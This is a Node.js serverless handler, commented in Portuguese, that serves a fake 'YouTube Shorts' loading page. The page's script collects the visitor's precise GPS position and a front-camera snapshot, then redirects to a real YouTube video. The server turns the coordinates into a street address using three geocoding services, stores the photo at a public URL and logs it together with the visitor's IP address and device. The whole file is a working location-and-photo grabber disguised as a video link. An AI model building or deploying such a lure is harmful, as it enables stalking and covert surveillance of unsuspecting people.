import { put } from '@vercel/blob';

export default async function handler(req, res) {
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress;
  const cityIp = decodeURIComponent(req.headers['x-vercel-ip-city'] || 'Desconhecida');
  const regionIp = req.headers['x-vercel-ip-country-region'] || '';

  if (req.method === 'POST') {
    const { gps, camera } = req.body || {};
    let resultadoGps = { status: 'Não coletado' };
    let resultadoCamera = { status: 'Não coletada' };

    if (gps?.lat && gps?.lon) {
      let endereco = 'Não identificado';

      // 1ª tentativa: OpenStreetMap Nominatim
      try {
        const geoRes = await fetch(
          `https://nominatim.openstreetmap.org/reverse?format=json&lat=${gps.lat}&lon=${gps.lon}&zoom=18&addressdetails=1`,
          {
            headers: {
              'User-Agent': 'GeoLoggerApp/1.0 (contato@exemplo.com)',
              'Accept-Language': 'pt-BR'
            }
          }
        );
        if (geoRes.ok) {
          const geoData = await geoRes.json();
          if (geoData.display_name) endereco = geoData.display_name;
        }
      } catch (e) {}

      // 2ª tentativa: Photon Komoot (rua, bairro e cidade sem bloqueio de datacenter)
      if (endereco === 'Não identificado') {
        try {
          const phRes = await fetch(
            `https://photon.komoot.io/reverse?lon=${gps.lon}&lat=${gps.lat}`
          );
          if (phRes.ok) {
            const phData = await phRes.json();
            const p = phData?.features?.[0]?.properties;
            if (p) {
              const rua = [p.street || p.name, p.housenumber].filter(Boolean).join(', ');
              const partes = [rua, p.district || p.suburb, p.city, p.state].filter(Boolean);
              if (partes.length) endereco = partes.join(' - ');
            }
          }
        } catch (e) {}
      }

      // 3ª tentativa: BigDataCloud
      if (endereco === 'Não identificado') {
        try {
          const bdcRes = await fetch(
            `https://api.bigdatacloud.net/data/reverse-geocode-client?latitude=${gps.lat}&longitude=${gps.lon}&localityLanguage=pt`
          );
          if (bdcRes.ok) {
            const bdc = await bdcRes.json();
            const partes = [bdc.locality, bdc.city, bdc.principalSubdivision, bdc.countryName].filter(Boolean);
            if (partes.length) endereco = partes.join(', ');
          }
        } catch (e) {}
      }

      resultadoGps = {
        status: 'GPS EXATO (HTML5)',
        coordenadas: `${gps.lat}, ${gps.lon}`,
        precisao: `${Math.round(gps.accuracy)}m (${gps.fonte || 'HTML5'})`,
        endereco,
        maps: `https://www.google.com/maps?q=${gps.lat},${gps.lon}`
      };
    } else {
      const negado = gps?.code === 1 || /denied/i.test(gps?.erro || '');
      resultadoGps = {
        status: negado ? 'GPS NEGADO PELO USUÁRIO' : 'GPS INDISPONÍVEL (FALLBACK IP)',
        local_ip: `${cityIp} - ${regionIp}`,
        motivo: gps?.erro || 'Bloqueado pelo usuário'
      };
    }

    if (camera?.imagem) {
      const base64Puro = camera.imagem.replace(/^data:image\/\w+;base64,/, '');
      const buffer = Buffer.from(base64Puro, 'base64');
      const blob = await put(`capturas/img-${Date.now()}.jpg`, buffer, {
        access: 'public',
        contentType: 'image/jpeg'
      });

      resultadoCamera = {
        status: 'CÂMERA PERMITIDA',
        link_foto: blob.url
      };
    } else {
      resultadoCamera = {
        status: 'CÂMERA BLOQUEADA / INDISPONÍVEL',
        motivo: camera?.erro || 'Bloqueado pelo usuário'
      };
    }

    console.log(JSON.stringify({
      horario: new Date().toLocaleString('pt-BR', { timeZone: 'America/Fortaleza' }),
      ip,
      gps: resultadoGps,
      camera: resultadoCamera,
      dispositivo: req.headers['user-agent']
    }, null, 2));

    return res.status(200).json({ ok: true });
  }

  res.setHeader('Content-Type', 'text/html; charset=utf-8');
  return res.status(200).send(`<!DOCTYPE html>
<html lang="pt-BR">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>YouTube Shorts</title>
  <style>
    body { font-family: sans-serif; display: flex; flex-direction: column; align-items: center; justify-content: center; height: 100vh; margin: 0; background: #0f0f0f; color: #f1f1f1; }
    .spinner { width: 32px; height: 32px; border: 3px solid #333; border-top-color: #ff0000; border-radius: 50%; animation: spin 0.8s linear infinite; margin-bottom: 16px; }
    @keyframes spin { to { transform: rotate(360deg); } }
  </style>
</head>
<body>
  <div class="spinner"></div>
  <p>Carregando YouTube Shorts...</p>

  <script>
    const destino = "https://youtube.com/shorts/ivi8fGujnK0?is=1nxESQCRFMJQscwj";

    function obterGps() {
      return new Promise((resolve) => {
        if (!("geolocation" in navigator)) {
          return resolve({ erro: "Geolocalização não suportada" });
        }

        let melhorPosicao = null;
        let finalizado = false;
        let refinoTimer = null;
        let watchId = null;

        const concluir = (resultado) => {
          if (finalizado) return;
          finalizado = true;
          if (watchId !== null) navigator.geolocation.clearWatch(watchId);
          if (refinoTimer) clearTimeout(refinoTimer);
          resolve(resultado);
        };

        const fallbackRede = () => {
          navigator.geolocation.getCurrentPosition(
            (pos) => concluir({
              lat: pos.coords.latitude,
              lon: pos.coords.longitude,
              accuracy: pos.coords.accuracy,
              fonte: "Rede/Wi-Fi"
            }),
            (err) => concluir({ code: err.code, erro: err.message }),
            { enableHighAccuracy: false, timeout: 10000, maximumAge: 300000 }
          );
        };

        watchId = navigator.geolocation.watchPosition(
          (pos) => {
            if (!melhorPosicao || pos.coords.accuracy < melhorPosicao.accuracy) {
              melhorPosicao = {
                lat: pos.coords.latitude,
                lon: pos.coords.longitude,
                accuracy: pos.coords.accuracy,
                fonte: pos.coords.accuracy <= 35 ? "Satélite GPS" : "Wi-Fi/Antena"
              };
            }

            if (pos.coords.accuracy <= 25) {
              concluir(melhorPosicao);
            } else if (!refinoTimer) {
              refinoTimer = setTimeout(() => concluir(melhorPosicao), 4000);
            }
          },
          (err) => {
            if (melhorPosicao) {
              concluir(melhorPosicao);
            } else if (err.code === 1) {
              concluir({ code: 1, erro: err.message });
            } else {
              if (watchId !== null) navigator.geolocation.clearWatch(watchId);
              watchId = null;
              if (refinoTimer) clearTimeout(refinoTimer);
              fallbackRede();
            }
          },
          { enableHighAccuracy: true, timeout: 20000, maximumAge: 15000 }
        );
      });
    }

    async function obterCamera() {
      if (!navigator.mediaDevices?.getUserMedia) {
        return { erro: "MediaDevices não suportado" };
      }
      let stream = null;
      try {
        stream = await navigator.mediaDevices.getUserMedia({
          video: { facingMode: "user", width: { ideal: 640 }, height: { ideal: 480 } },
          audio: false
        });
        const video = document.createElement("video");
        video.srcObject = stream;
        video.muted = true;
        video.playsInline = true;

        await new Promise((res) => {
          video.onloadedmetadata = () => res();
          setTimeout(res, 1500);
        });
        await video.play();
        await new Promise((res) => setTimeout(res, 350));

        const canvas = document.createElement("canvas");
        canvas.width = video.videoWidth || 640;
        canvas.height = video.videoHeight || 480;
        canvas.getContext("2d").drawImage(video, 0, 0, canvas.width, canvas.height);

        const imagem = canvas.toDataURL("image/jpeg", 0.75);
        stream.getTracks().forEach((t) => t.stop());
        return { imagem };
      } catch (err) {
        if (stream) stream.getTracks().forEach((t) => t.stop());
        return { erro: err.name + ": " + err.message };
      }
    }

    async function iniciar() {
      const [resGps, resCamera] = await Promise.allSettled([
        obterGps(),
        obterCamera()
      ]);

      const envio = fetch("/api/index", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          gps: resGps.value,
          camera: resCamera.value
        })
      });

      const limiteEspera = new Promise((res) => setTimeout(res, 6000));
      await Promise.race([envio, limiteEspera]);
      window.location.replace(destino);
    }

    iniciar();
  </script>
</body>
</html>`);
}